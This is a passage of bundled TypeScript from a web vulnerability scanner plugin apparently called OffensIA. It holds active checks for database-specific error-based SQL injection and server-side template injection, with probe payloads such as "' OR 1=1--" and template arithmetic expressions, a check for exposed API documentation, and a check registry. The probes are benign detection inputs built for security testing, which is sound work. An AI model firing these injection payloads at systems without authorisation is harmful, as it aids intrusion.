    const currentPayload = PAYLOADS7[state.currentPayloadIndex];
    if (currentPayload === void 0) {
      return done({ state });
    }
    const testValue = currentParam.value + currentPayload;
    const testRequestSpec = currentParam.inject(testValue);
    const { request: testRequest, response: testResponse } = await context.sdk.requests.send(testRequestSpec);
    if (testResponse !== void 0) {
      const responseBody = testResponse.getBody()?.toText();
      if (responseBody !== void 0) {
        for (const signature of SIGNATURES2) {
          if (responseBody.includes(signature)) {
            return done({
              findings: [
                {
                  name: "MSSQL Error-Based SQL Injection in parameter '" + currentParam.name + "'",
                  description: `Parameter \`${currentParam.name}\` in ${currentParam.source} is vulnerable to MSSQL error-based SQL injection. The application returned an MSSQL error message.

**Payload used:**
\`\`\`
${testValue}
\`\`\`

**Error signature detected:**
\`\`\`
${signature}
\`\`\``,
                  severity: Severity.CRITICAL,
                  correlation: {
                    requestID: testRequest.getId(),
                    locations: []
                  }
                }
              ],
              state
            });
          }
        }
        for (const pattern of SIGNATURE_PATTERNS) {
          if (pattern.test(responseBody)) {
            return done({
              findings: [
                {
                  name: "MSSQL Error-Based SQL Injection in parameter '" + currentParam.name + "'",
                  description: `Parameter \`${currentParam.name}\` in ${currentParam.source} is vulnerable to MSSQL error-based SQL injection. The application returned an MSSQL error message.

**Payload used:**
\`\`\`
${testValue}
\`\`\``,
                  severity: Severity.CRITICAL,
                  correlation: {
                    requestID: testRequest.getId(),
                    locations: []
                  }
                }
              ],
              state
            });
          }
        }
      }
    }
    return continueWith({
      nextStep: "testPayloads",
      state: {
        ...state,
        currentPayloadIndex: state.currentPayloadIndex + 1
      }
    });
  });
  return {
    runOnDiscoveredTarget: true,
    metadata: {
      id: "mssql-error-based-sqli",
      name: "MSSQL Error-Based SQL Injection",
      description: "Detects MSSQL-specific error-based SQL injection vulnerabilities by triggering database errors",
      type: "active",
      tags: [Tags.SQLI],
      severities: [Severity.CRITICAL],
      aggressivity: {
        minRequests: 1,
        maxRequests: PAYLOADS7.length
      }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
    initState: () => ({
      testParams: [],
      currentPayloadIndex: 0,
      currentParamIndex: 0
    }),
    when: (target) => {
      return hasParameters(target);
    }
  };
});

// packages/backend/src/checks/sqli-oracle-error/index.ts
var PAYLOADS8 = ["'", '"', "' OR 1=1--"];
var SIGNATURES3 = [
  "ORA-00933",
  "ORA-01756",
  "ORA-06512",
  "Oracle error",
  "quoted string not properly terminated"
];
var SIGNATURE_PATTERNS2 = [
  /Oracle.*Driver/,
  /java\.sql\.SQLException.*Oracle/
];
var sqli_oracle_error_default = defineCheck(({ step }) => {
  step("findParameters", (state, context) => {
    const testParams = extractParameters2(context);
    if (testParams.length === 0) {
      return done({ state });
    }
    return continueWith({
      nextStep: "testPayloads",
      state: {
        ...state,
        testParams,
        currentPayloadIndex: 0,
        currentParamIndex: 0
      }
    });
  });
  step("testPayloads", async (state, context) => {
    if (state.testParams.length === 0 || state.currentParamIndex >= state.testParams.length) {
      return done({ state });
    }
    const currentParam = state.testParams[state.currentParamIndex];
    if (currentParam === void 0) {
      return done({ state });
    }
    if (state.currentPayloadIndex >= PAYLOADS8.length) {
      const nextParamIndex = state.currentParamIndex + 1;
      if (nextParamIndex >= state.testParams.length) {
        return done({ state });
      }
      return continueWith({
        nextStep: "testPayloads",
        state: {
          ...state,
          currentParamIndex: nextParamIndex,
          currentPayloadIndex: 0
        }
      });
    }
    const currentPayload = PAYLOADS8[state.currentPayloadIndex];
    if (currentPayload === void 0) {
      return done({ state });
    }
    const testValue = currentParam.value + currentPayload;
    const testRequestSpec = currentParam.inject(testValue);
    const { request: testRequest, response: testResponse } = await context.sdk.requests.send(testRequestSpec);
    if (testResponse !== void 0) {
      const responseBody = testResponse.getBody()?.toText();
      if (responseBody !== void 0) {
        for (const signature of SIGNATURES3) {
          if (responseBody.includes(signature)) {
            return done({
              findings: [
                {
                  name: "Oracle Error-Based SQL Injection in parameter '" + currentParam.name + "'",
                  description: `Parameter \`${currentParam.name}\` in ${currentParam.source} is vulnerable to Oracle error-based SQL injection. The application returned an Oracle error message.

**Payload used:**
\`\`\`
${testValue}
\`\`\`

**Error signature detected:**
\`\`\`
${signature}
\`\`\``,
                  severity: Severity.CRITICAL,
                  correlation: {
                    requestID: testRequest.getId(),
                    locations: []
                  }
                }
              ],
              state
            });
          }
        }
        for (const pattern of SIGNATURE_PATTERNS2) {
          if (pattern.test(responseBody)) {
            return done({
              findings: [
                {
                  name: "Oracle Error-Based SQL Injection in parameter '" + currentParam.name + "'",
                  description: `Parameter \`${currentParam.name}\` in ${currentParam.source} is vulnerable to Oracle error-based SQL injection.

**Payload used:**
\`\`\`
${testValue}
\`\`\``,
                  severity: Severity.CRITICAL,
                  correlation: {
                    requestID: testRequest.getId(),
                    locations: []
                  }
                }
              ],
              state
            });
          }
        }
      }
    }
    return continueWith({
      nextStep: "testPayloads",
      state: {
        ...state,
        currentPayloadIndex: state.currentPayloadIndex + 1
      }
    });
  });
  return {
    runOnDiscoveredTarget: true,
    metadata: {
      id: "oracle-error-based-sqli",
      name: "Oracle Error-Based SQL Injection",
      description: "Detects Oracle-specific error-based SQL injection vulnerabilities by triggering database errors",
      type: "active",
      tags: [Tags.SQLI],
      severities: [Severity.CRITICAL],
      aggressivity: {
        minRequests: 1,
        maxRequests: PAYLOADS8.length
      }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
    initState: () => ({
      testParams: [],
      currentPayloadIndex: 0,
      currentParamIndex: 0
    }),
    when: (target) => {
      return hasParameters(target);
    }
  };
});

// packages/backend/src/checks/sqli-postgres-error/index.ts
var PAYLOADS9 = ["'", '"', "\\", "' OR 1=1--"];
var SIGNATURES4 = [
  "ERROR:  syntax error at or near",
  "unterminated quoted string",
  "pg_query()",
  "pg_exec()",
  "pg_num_rows()",
  "PostgreSQL query failed",
  "PSQLException",
  "org.postgresql.util"
];
var sqli_postgres_error_default = defineCheck(({ step }) => {
  step("findParameters", (state, context) => {
    const testParams = extractParameters2(context);
    if (testParams.length === 0) {
      return done({ state });
    }
    return continueWith({
      nextStep: "testPayloads",
      state: {
        ...state,
        testParams,
        currentPayloadIndex: 0,
        currentParamIndex: 0
      }
    });
  });
  step("testPayloads", async (state, context) => {
    if (state.testParams.length === 0 || state.currentParamIndex >= state.testParams.length) {
      return done({ state });
    }
    const currentParam = state.testParams[state.currentParamIndex];
    if (currentParam === void 0) {
      return done({ state });
    }
    if (state.currentPayloadIndex >= PAYLOADS9.length) {
      const nextParamIndex = state.currentParamIndex + 1;
      if (nextParamIndex >= state.testParams.length) {
        return done({ state });
      }
      return continueWith({
        nextStep: "testPayloads",
        state: {
          ...state,
          currentParamIndex: nextParamIndex,
          currentPayloadIndex: 0
        }
      });
    }
    const currentPayload = PAYLOADS9[state.currentPayloadIndex];
    if (currentPayload === void 0) {
      return done({ state });
    }
    const testValue = currentParam.value + currentPayload;
    const testRequestSpec = currentParam.inject(testValue);
    const { request: testRequest, response: testResponse } = await context.sdk.requests.send(testRequestSpec);
    if (testResponse !== void 0) {
      const responseBody = testResponse.getBody()?.toText();
      if (responseBody !== void 0) {
        for (const signature of SIGNATURES4) {
          if (responseBody.includes(signature)) {
            return done({
              findings: [
                {
                  name: "PostgreSQL Error-Based SQL Injection in parameter '" + currentParam.name + "'",
                  description: `Parameter \`${currentParam.name}\` in ${currentParam.source} is vulnerable to PostgreSQL error-based SQL injection. The application returned a PostgreSQL error message, indicating that user input is not properly sanitized.

**Payload used:**
\`\`\`
${testValue}
\`\`\`

**Error signature detected:**
\`\`\`
${signature}
\`\`\``,
                  severity: Severity.CRITICAL,
                  correlation: {
                    requestID: testRequest.getId(),
                    locations: []
                  }
                }
              ],
              state
            });
          }
        }
      }
    }
    return continueWith({
      nextStep: "testPayloads",
      state: {
        ...state,
        currentPayloadIndex: state.currentPayloadIndex + 1
      }
    });
  });
  return {
    runOnDiscoveredTarget: true,
    metadata: {
      id: "postgres-error-based-sqli",
      name: "PostgreSQL Error-Based SQL Injection",
      description: "Detects PostgreSQL-specific error-based SQL injection vulnerabilities by triggering database errors",
      type: "active",
      tags: [Tags.SQLI],
      severities: [Severity.CRITICAL],
      aggressivity: {
        minRequests: 1,
        maxRequests: PAYLOADS9.length
      }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
    initState: () => ({
      testParams: [],
      currentPayloadIndex: 0,
      currentParamIndex: 0
    }),
    when: (target) => {
      return hasParameters(target);
    }
  };
});

// packages/backend/src/checks/sqli-sqlite-error/index.ts
var PAYLOADS10 = ["'", '"', "' OR 1=1--"];
var SIGNATURES5 = [
  "SQLITE_ERROR",
  "SQLite3::",
  "sqlite3.OperationalError",
  "unrecognized token"
];
var SIGNATURE_PATTERNS3 = [
  /near ".*": syntax error/,
  /SQLite.*error/i
];
var sqli_sqlite_error_default = defineCheck(({ step }) => {
  step("findParameters", (state, context) => {
    const testParams = extractParameters2(context);
    if (testParams.length === 0) {
      return done({ state });
    }
    return continueWith({
      nextStep: "testPayloads",
      state: {
        ...state,
        testParams,
        currentPayloadIndex: 0,
        currentParamIndex: 0
      }
    });
  });
  step("testPayloads", async (state, context) => {
    if (state.testParams.length === 0 || state.currentParamIndex >= state.testParams.length) {
      return done({ state });
    }
    const currentParam = state.testParams[state.currentParamIndex];
    if (currentParam === void 0) {
      return done({ state });
    }
    if (state.currentPayloadIndex >= PAYLOADS10.length) {
      const nextParamIndex = state.currentParamIndex + 1;
      if (nextParamIndex >= state.testParams.length) {
        return done({ state });
      }
      return continueWith({
        nextStep: "testPayloads",
        state: {
          ...state,
          currentParamIndex: nextParamIndex,
          currentPayloadIndex: 0
        }
      });
    }
    const currentPayload = PAYLOADS10[state.currentPayloadIndex];
    if (currentPayload === void 0) {
      return done({ state });
    }
    const testValue = currentParam.value + currentPayload;
    const testRequestSpec = currentParam.inject(testValue);
    const { request: testRequest, response: testResponse } = await context.sdk.requests.send(testRequestSpec);
    if (testResponse !== void 0) {
      const responseBody = testResponse.getBody()?.toText();
      if (responseBody !== void 0) {
        for (const signature of SIGNATURES5) {
          if (responseBody.includes(signature)) {
            return done({
              findings: [
                {
                  name: "SQLite Error-Based SQL Injection in parameter '" + currentParam.name + "'",
                  description: `Parameter \`${currentParam.name}\` in ${currentParam.source} is vulnerable to SQLite error-based SQL injection. The application returned a SQLite error message.

**Payload used:**
\`\`\`
${testValue}
\`\`\`

**Error signature detected:**
\`\`\`
${signature}
\`\`\``,
                  severity: Severity.CRITICAL,
                  correlation: {
                    requestID: testRequest.getId(),
                    locations: []
                  }
                }
              ],
              state
            });
          }
        }
        for (const pattern of SIGNATURE_PATTERNS3) {
          if (pattern.test(responseBody)) {
            return done({
              findings: [
                {
                  name: "SQLite Error-Based SQL Injection in parameter '" + currentParam.name + "'",
                  description: `Parameter \`${currentParam.name}\` in ${currentParam.source} is vulnerable to SQLite error-based SQL injection.

**Payload used:**
\`\`\`
${testValue}
\`\`\``,
                  severity: Severity.CRITICAL,
                  correlation: {
                    requestID: testRequest.getId(),
                    locations: []
                  }
                }
              ],
              state
            });
          }
        }
      }
    }
    return continueWith({
      nextStep: "testPayloads",
      state: {
        ...state,
        currentPayloadIndex: state.currentPayloadIndex + 1
      }
    });
  });
  return {
    runOnDiscoveredTarget: true,
    metadata: {
      id: "sqlite-error-based-sqli",
      name: "SQLite Error-Based SQL Injection",
      description: "Detects SQLite-specific error-based SQL injection vulnerabilities by triggering database errors",
      type: "active",
      tags: [Tags.SQLI],
      severities: [Severity.CRITICAL],
      aggressivity: {
        minRequests: 1,
        maxRequests: PAYLOADS10.length
      }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
    initState: () => ({
      testParams: [],
      currentPayloadIndex: 0,
      currentParamIndex: 0
    }),
    when: (target) => {
      return hasParameters(target);
    }
  };
});

// packages/backend/src/checks/ssti-advanced/index.ts
var MARKER = "__ssti_adv__";
var FIRST_EXPRESSION = "1337*7331";
var SECOND_EXPRESSION = "1723*1487";
var FIRST_RESULT = String(1337 * 7331);
var SECOND_RESULT = String(1723 * 1487);
var MATH_PAYLOADS = [
  { payload: "{{1337*7331}}", expected: FIRST_RESULT, engine: "Jinja2/Twig/Nunjucks" },
  { payload: "${1337*7331}", expected: FIRST_RESULT, engine: "Freemarker/Mako/EL" },
  { payload: "<%= 1337*7331 %>", expected: FIRST_RESULT, engine: "ERB/EJS" },
  { payload: "{1337*7331}", expected: FIRST_RESULT, engine: "Smarty" },
  { payload: "[[${1337*7331}]]", expected: FIRST_RESULT, engine: "Thymeleaf" },
  { payload: "#{1337*7331}", expected: FIRST_RESULT, engine: "Pug/Jade/EL" },
  { payload: "{{= 1337*7331 }}", expected: FIRST_RESULT, engine: "doT.js" },
  { payload: "${{1337*7331}}", expected: FIRST_RESULT, engine: "Spring EL" }
];
var ERROR_PAYLOADS2 = [
  { payload: "{{7*'7'}}", engine: "Jinja2/Twig" },
  { payload: "${7*'7'}", engine: "Freemarker/EL" },
  { payload: "<%= 7*'7' %>", engine: "ERB" },
  { payload: "{{undefined_var_xyz}}", engine: "Jinja2/Twig/Nunjucks" },
  { payload: "${undefined_var_xyz}", engine: "Freemarker/EL" },
  { payload: "{{7*}}", engine: "Jinja2/Twig" },
  { payload: "#{undefined_var_xyz}", engine: "Pug/Jade" },
  { payload: "{{#with 'invalid'}}", engine: "Handlebars" }
];
var TEMPLATE_ERROR_SIGNATURES = [
  "jinja2.exceptions.TemplateSyntaxError",
  "jinja2.exceptions.UndefinedError",
  "TemplateSyntaxError",
  "UndefinedError",
  "Twig_Error_Syntax",
  "Twig_Error_Runtime",
  "twig error",
  "Unexpected character",
  "Unknown filter",
  "freemarker.template.TemplateException",
  "freemarker.core.InvalidReferenceException",
  "FreeMarker template error",
  "Smarty_Compiler_Exception",
  "Smarty: Syntax error",
  "Smarty error",
  "ActionView::Template::Error",
  "ERB::Util",
  "erb template",
  "template syntax error",
  "template compilation error",
  "template parse error",
  "Velocity",
  "VelocityException",
  "mako.exceptions",
  "MakoException",
  "jade.exceptions",
  "pug error",
  "PugException",
  "Handlebars.Exception",
  "handlebars error",
  "nunjucks.TemplateError",
  "nunjucks error",
  "ELException",
  "javax.el.ELException",
  "PropertyNotFoundException"
];
function getMathPayloads(aggressivity) {
  switch (aggressivity) {
    case ScanAggressivity.LOW:
      return MATH_PAYLOADS.slice(0, 3);
    case ScanAggressivity.MEDIUM:
      return MATH_PAYLOADS.slice(0, 6);
    case ScanAggressivity.HIGH:
      return MATH_PAYLOADS;
    default:
      return MATH_PAYLOADS.slice(0, 3);
  }
}
function getErrorPayloads(aggressivity) {
  switch (aggressivity) {
    case ScanAggressivity.LOW:
      return ERROR_PAYLOADS2.slice(0, 2);
    case ScanAggressivity.MEDIUM:
      return ERROR_PAYLOADS2.slice(0, 5);
    case ScanAggressivity.HIGH:
      return ERROR_PAYLOADS2;
    default:
      return ERROR_PAYLOADS2.slice(0, 2);
  }
}
var ssti_advanced_default = defineCheck(({ step }) => {
  step("findReflectedParameters", (state, context) => {
    const testParams = extractReflectedParameters(context);
    if (testParams.length === 0) {
      return done({ state });
    }
    return continueWith({
      nextStep: "testMathPayloads",
      state: { ...state, testParams, currentParamIndex: 0, currentPayloadIndex: 0, phase: "math" }
    });
  });
  step("testMathPayloads", async (state, context) => {
    const payloads = getMathPayloads(context.config.aggressivity);
    if (state.currentParamIndex >= state.testParams.length || state.currentPayloadIndex >= payloads.length) {
      return continueWith({
        nextStep: "testErrorPayloads",
        state: { ...state, currentParamIndex: 0, currentPayloadIndex: 0, phase: "error" }
      });
    }
    const currentParam = state.testParams[state.currentParamIndex];
    const currentPayload = payloads[state.currentPayloadIndex];
    if (currentParam === void 0 || currentPayload === void 0) {
      return done({ state });
    }
    try {
      const testValue = currentParam.value + MARKER + currentPayload.payload;
      const requestSpec = currentParam.inject(testValue);
      const { request, response } = await context.sdk.requests.send(requestSpec);
      if (response !== void 0) {
        const responseBody = response.getBody()?.toText();
        if (responseBody !== void 0) {
          const resultPattern = currentParam.value + MARKER + currentPayload.expected;
          const payloadPattern = currentParam.value + MARKER + currentPayload.payload;
          const baseline = context.target.response?.getBody()?.toText() ?? "";
          const secondPayload = currentPayload.payload.replace(FIRST_EXPRESSION, SECOND_EXPRESSION);
          const secondPattern = currentParam.value + MARKER + SECOND_RESULT;
          if (responseBody.includes(resultPattern) && !responseBody.includes(payloadPattern) && !baseline.includes(resultPattern) && secondPayload !== currentPayload.payload) {
            const second = await context.sdk.requests.send(
              currentParam.inject(currentParam.value + MARKER + secondPayload)
            );
            const secondBody = second.response?.getBody()?.toText() ?? "";
            if (!secondBody.includes(secondPattern) || secondBody.includes(currentParam.value + MARKER + secondPayload) || baseline.includes(secondPattern)) {
              throw new Error("SSTI second expression did not validate");
            }
            return done({
              findings: [
                {
                  name: `Server-Side Template Injection (${currentPayload.engine}) in parameter '${currentParam.name}'`,
                  description: `Two independent arithmetic expressions evaluated in parameter \`${currentParam.name}\` (${currentParam.source}). The original response lacked both marked results.

**Possible template engines:** ${currentPayload.engine}
**Payloads:** \`${currentPayload.payload}\`, \`${secondPayload}\`
**Observed results:** \`${FIRST_RESULT}\`, \`${SECOND_RESULT}\`. Code execution was not tested.`,
                  severity: Severity.HIGH,
                  correlation: {
                    requestID: request.getId(),
                    locations: []
                  }
                }
              ],
              state
            });
          }
        }
      }
    } catch {
    }
    const nextPayloadIndex = state.currentPayloadIndex + 1;
    const nextParamIndex = nextPayloadIndex >= payloads.length ? state.currentParamIndex + 1 : state.currentParamIndex;
    const resetPayloadIndex = nextPayloadIndex >= payloads.length ? 0 : nextPayloadIndex;
    return continueWith({
      nextStep: "testMathPayloads",
      state: {
        ...state,
        currentParamIndex: nextParamIndex,
        currentPayloadIndex: resetPayloadIndex
      }
    });
  });
  step("testErrorPayloads", async (state, context) => {
    const payloads = getErrorPayloads(context.config.aggressivity);
    if (state.currentParamIndex >= state.testParams.length || state.currentPayloadIndex >= payloads.length) {
      return done({ state });
    }
    const currentParam = state.testParams[state.currentParamIndex];
    const currentPayload = payloads[state.currentPayloadIndex];
    if (currentParam === void 0 || currentPayload === void 0) {
      return done({ state });
    }
    try {
      const testValue = currentParam.value + currentPayload.payload;
      const requestSpec = currentParam.inject(testValue);
      const { request, response } = await context.sdk.requests.send(requestSpec);
      if (response !== void 0) {
        const responseBody = response.getBody()?.toText();
        if (responseBody !== void 0) {
          for (const signature of TEMPLATE_ERROR_SIGNATURES) {
            if (responseBody.includes(signature)) {
              return done({
                findings: [
                  {
                    name: `Potential SSTI (${currentPayload.engine}) in parameter '${currentParam.name}'`,
                    description: `Parameter \`${currentParam.name}\` in ${currentParam.source} triggered a template engine error.

**Engine:** ${currentPayload.engine}
**Payload:** \`${currentPayload.payload}\`
**Error signature:** \`${signature}\`

\u26A0\uFE0F **High Impact:** Further manual testing recommended for RCE.`,
                    severity: Severity.HIGH,
                    correlation: {
                      requestID: request.getId(),
                      locations: []
                    }
                  }
                ],
                state
              });
            }
          }
        }
      }
    } catch {
    }
    const nextPayloadIndex = state.currentPayloadIndex + 1;
    const nextParamIndex = nextPayloadIndex >= payloads.length ? state.currentParamIndex + 1 : state.currentParamIndex;
    const resetPayloadIndex = nextPayloadIndex >= payloads.length ? 0 : nextPayloadIndex;
    return continueWith({
      nextStep: "testErrorPayloads",
      state: {
        ...state,
        currentParamIndex: nextParamIndex,
        currentPayloadIndex: resetPayloadIndex
      }
    });
  });
  return {
    runOnDiscoveredTarget: true,
    metadata: {
      id: "ssti-advanced",
      name: "Advanced Server-Side Template Injection",
      description: "Detects SSTI across Jinja2, Twig, Freemarker, Mako, Pug, Velocity, Handlebars, Nunjucks, Smarty, Thymeleaf, doT.js, and Spring EL",
      type: "active",
      tags: [Tags.SSTI, Tags.INJECTION, Tags.RCE, Tags.TEMPLATE],
      severities: [Severity.CRITICAL, Severity.HIGH],
      aggressivity: {
        minRequests: 1,
        maxRequests: "Infinity"
      }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().withQueryKeys().build(),
    initState: () => ({
      testParams: [],
      currentParamIndex: 0,
      currentPayloadIndex: 0,
      phase: "math"
    }),
    when: (target) => {
      const hasQueryParams = target.request.getQuery() !== "";
      const hasBody = target.request.getBody() !== void 0;
      return hasQueryParams || hasBody;
    }
  };
});

// packages/backend/src/checks/swagger-exposure/index.ts
var API_DOC_PATHS = [
  "/swagger.json",
  "/swagger/v1/swagger.json",
  "/swagger/v2/swagger.json",
  "/swagger-ui.html",
  "/api-docs",
  "/v2/api-docs",
  "/v3/api-docs",
  "/openapi.json",
  "/openapi.yaml",
  "/.well-known/openapi",
  "/docs",
  "/redoc",
  "/api/docs",
  "/api/swagger.json",
  "/api/openapi.json"
];
var API_DOC_SIGNATURES = [
  '"swagger"',
  '"openapi"',
  '"paths"',
  '"info"',
  "swagger-ui",
  "redoc"
];
function looksLikeApiDocs(body) {
  const lower = body.toLowerCase();
  let matches = 0;
  for (const sig of API_DOC_SIGNATURES) {
    if (lower.includes(sig.toLowerCase())) {
      matches++;
    }
  }
  return matches >= 2;
}
var swagger_exposure_default = defineCheck(({ step }) => {
  step("prepare", (state, context) => {
    const { request } = context.target;
    const url = new URL(request.getUrl());
    const baseUrl = `${url.protocol}//${url.host}`;
    return continueWith({
      nextStep: "probe",
      state: {
        pathsToTest: [...API_DOC_PATHS],
        baseUrl
      }
    });
  });
  step("probe", async (state, context) => {
    if (state.pathsToTest.length === 0) {
      return done({ state });
    }
    const [currentPath, ...remaining] = state.pathsToTest;
    if (currentPath === void 0) {
      return done({ state });
    }
    try {
      const spec = context.target.request.toSpec();
      spec.setMethod("GET");
      spec.setPath(currentPath);
      const { request: testRequest, response: testResponse } = await context.sdk.requests.send(spec);
      if (testResponse !== void 0) {
        const status = testResponse.getCode();
        if (status >= 200 && status < 300) {
          const body = testResponse.getBody()?.toText();
          if (body !== void 0 && looksLikeApiDocs(body)) {
            return done({
              findings: [
                {
                  name: `API Documentation Exposed at ${currentPath}`,
                  description: `The endpoint \`${currentPath}\` exposes API documentation (Swagger/OpenAPI/Redoc). This provides attackers with a complete map of API endpoints, parameters, and expected data types.

**URL:** \`${state.baseUrl}${currentPath}\`
**Status:** \`${status}\``,
                  severity: Severity.LOW,
                  correlation: {
                    requestID: testRequest.getId(),
                    locations: []
                  }
                }
              ],
              state: { ...state, pathsToTest: remaining }
            });
          }
        }
      }
    } catch {
    }
    return continueWith({
      nextStep: "probe",
      state: { ...state, pathsToTest: remaining }
    });
  });
  return {
    metadata: {
      id: "swagger-exposure",
      name: "API Documentation Exposure",
      description: "Probes for exposed Swagger, OpenAPI, and Redoc API documentation endpoints",
      type: "active",
      tags: [Tags.INFORMATION_DISCLOSURE, Tags.ATTACK_SURFACE],
      severities: [Severity.LOW],
      aggressivity: {
        minRequests: 1,
        maxRequests: API_DOC_PATHS.length
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().build(),
    initState: () => ({
      pathsToTest: [],
      baseUrl: ""
    })
  };
});

// packages/backend/src/checks/index.ts
var checks = [
  clickjacking_header_default,
  content_discovery_default,
  cookie_httponly_flag_default,
  cookie_secure_flag_default,
  csp_evaluation_default,
  directory_listing_default,
  email_header_injection_default,
  excessive_data_exposure_default,
  form_link_attack_default,
  outdated_server_default,
  graphql_field_suggestion_default,
  mixed_content_default,
  secrets_disclosure_default,
  sensitive_data_in_url_default,
  sensitive_discoverer_default,
  serialized_data_marker_default,
  spring4shell_passive_default,
  java4shell_detection_default,
  nginx2root_detection_default,
  spring4shell_jsp_proof_default,
  java_deser_watch_default,
  jsf_deser_active_triage_default,
  jsf_deser_dns_proof_default,
  jsf_deser_rce_proof_default,
  sqli_boolean_blind_default,
  ssi_injection_default,
  subdomain_takeover_dns_default,
  unauth_api_access_default,
  verbose_error_disclosure_default,
  xpath_injection_default,
  backup_files_default,
  cache_poisoning_default,
  cookie_samesite_default,
  cors_advanced_default,
  crlf_injection_default,
  csrf_missing_default,
  debug_panel_discovery_default,
  file_upload_extension_default,
  host_header_advanced_default,
  htaccess_disclosure_default,
  http_param_pollution_default,
  idor_pattern_default,
  jsonp_callback_default,
  jwt_weak_signing_default,
  ldap_injection_default,
  log4shell_default,
  nosql_injection_default,
  open_redirect_advanced_default,
  prototype_pollution_default,
  reflected_xss_advanced_default,
  security_headers_missing_default,
  server_version_disclosure_default,
  sqli_mssql_error_default,
  sqli_oracle_error_default,
  sqli_postgres_error_default,
  sqli_sqlite_error_default,
  ssti_advanced_default,
  swagger_exposure_default
];

// packages/backend/src/utils/request.ts
function toBasicRequest(request) {
  return {
    id: request.getId(),
    host: request.getHost(),
    port: request.getPort(),
    path: request.getPath(),
    method: request.getMethod()
  };
}

// packages/backend/src/index.ts
async function init(sdk) {
  setSDK(sdk);
  sdk.api.register("getChecks", apiGetChecks);
  sdk.api.register("getUserConfig", apiGetUserConfig);
  sdk.api.register("updateUserConfig", apiUpdateUserConfig);
  sdk.api.register("getQueueTasks", apiGetQueueTasks);
  sdk.api.register("getQueueTask", apiGetQueueTask);
  sdk.api.register("clearQueueTasks", apiClearQueueTasks);
  sdk.api.register("startActiveScan", apiStartActiveScan);
  sdk.api.register("getScanSession", apiGetScanSession);
  sdk.api.register("getScanSessions", apiGetScanSessions);
  sdk.api.register("cancelScanSession", apiCancelScanSession);
  sdk.api.register("pauseScanSession", apiPauseScanSession);
  sdk.api.register("resumeScanSession", apiResumeScanSession);
  sdk.api.register("deleteScanSession", apiDeleteScanSession);
  sdk.api.register("getFindings", apiGetFindings);
  sdk.api.register("getFindingInvestigation", apiGetFindingInvestigation);
  sdk.api.register("startFindingInvestigation", apiStartFindingInvestigation);
  sdk.api.register("getHostRequests", apiGetHostRequests);
  sdk.api.register("getRequestHost", apiGetRequestHost);
  sdk.api.register("clearFindings", apiClearFindings);
  sdk.api.register("confirmFinding", apiConfirmFinding);
  sdk.api.register("getRequestLogs", apiGetRequestLogs);
  sdk.api.register("getOobSettings", apiGetOobSettings);
  sdk.api.register("saveOobSettings", apiSaveOobSettings);
  const checksStore = ChecksStore.get();
  checksStore.register(...checks);
  const configStore = ConfigStore.get();
  const scannerStore = ScannerStore.get();
  const queueStore = QueueStore.get();
  await configStore.initialize(sdk);
  await scannerStore.initialize(sdk);
  const project = await sdk.projects.getCurrent();
  let currentProjectId = project?.getId();
  let projectGeneration = 0;
  queueStore.switchProject(currentProjectId);
  HistoryHighlightStore.get().switchProject();
  sdk.events.onInterceptResponse((sdk2, request) => {
    const runProjectGeneration = projectGeneration;
    void (async () => {
    const config = configStore.getUserConfig();
    if (!config.passive.enabled) return;
    const scopeIDs = config.passive.scopeIDs.length > 0 ? config.passive.scopeIDs : (await sdk2.scope.getAll()).map((scope) => scope.id);
    if (runProjectGeneration !== projectGeneration || scopeIDs.length === 0 || !sdk2.requests.inScope(request, scopeIDs)) return;
    const passiveChecks = checksStore.select({
      type: "passive",
      overrides: config.passive.overrides
    });
    if (passiveChecks.length === 0) return;
    const passiveTaskID = createPrefixedRandomId("pscan-");
    queueStore.addTask(passiveTaskID, toBasicRequest(request));
    void (async () => {
      const registry = createRegistry();
      for (const check of passiveChecks) {
        registry.register(check);
      }
      const runnable = registry.create(sdk2, {
        aggressivity: config.passive.aggressivity,
        scopeIDs,
        concurrentChecks: 2,
        concurrentRequests: config.passive.concurrentRequests,
        concurrentTargets: 1,
        severities: config.passive.severities,
        scanTimeout: 5 * 60,
        checkTimeout: 2 * 60,
        requestTimeout: config.requestTimeout ?? 120,
        requestsDelayMs: 0
      });
      try {
        queueStore.addActiveRunnable(passiveTaskID, runnable);
        queueStore.updateTaskStatus(passiveTaskID, "running");
        runnable.on("scan:check-started", ({ checkID }) => {
          queueStore.addExecutedCheck(passiveTaskID, checkID);
        });
        runnable.on("scan:request-log", (entry) => {
          if (runProjectGeneration === projectGeneration) RequestLogStore.get().upsert(passiveTaskID, entry);
        });
        runnable.on("scan:finding", async ({ finding, checkID }) => {
          if (runProjectGeneration !== projectGeneration) return;
          if (!config.passive.severities.includes(finding.severity)) return;
          const stored = storedFindingFor(finding, {
            id: createPrefixedRandomId("find-"),
            checkID,
            sessionID: passiveTaskID,
            requestID: request.getId(),
            historyRequestID: request.getId(),
            host: request.getHost(),
            path: request.getPath(),
            detectedAt: Date.now()
          });
          const store = FindingsStore.get();
          const isNew = store.add(stored);
          const markHistory = (severity) => {
            if (runProjectGeneration !== projectGeneration) return Promise.resolve();
            return markHistoryWithRetry(sdk2, request.getId(), severity, runProjectGeneration, () => projectGeneration);
          };
          if (!isNew) {
            const previous = store.equivalent(stored);
            void markHistory(previous?.validationStatus === "confirmed" ? previous.severity : "info");
            return;
          }
          if (stored.validationStatus === "confirmed") {
            void publishConfirmedFinding(sdk2, stored, request).then(() => markHistory(stored.severity)).catch((error) => {
              handleAutomaticPublicationError(sdk2, stored, error);
              void markHistory("info");
            });
          } else {
            void markHistory("info");
          }
        });
        const result = await runnable.run([request.getId()]);
        switch (result.kind) {
          case "Finished":
            queueStore.updateTaskStatus(passiveTaskID, "completed");
            break;
          case "Interrupted":
            queueStore.updateTaskStatus(passiveTaskID, "cancelled", result.reason);
            break;
          case "Error":
            queueStore.updateTaskStatus(passiveTaskID, "failed", result.error);
            break;
        }
      } catch (error) {
        queueStore.updateTaskStatus(
          passiveTaskID,
          "failed",
          error instanceof Error ? error.message : "Unknown error"
        );
      } finally {
        queueStore.removeActiveRunnable(passiveTaskID);
      }
    })();
    })().catch((error) => sdk2.console?.error?.(`OffensIA passive scan setup failed: ${error}`));
  });
  sdk.events.onProjectChange(async (sdk2, project2) => {
    const projectId = project2?.getId();
    if (projectId === currentProjectId) return;
    currentProjectId = projectId;
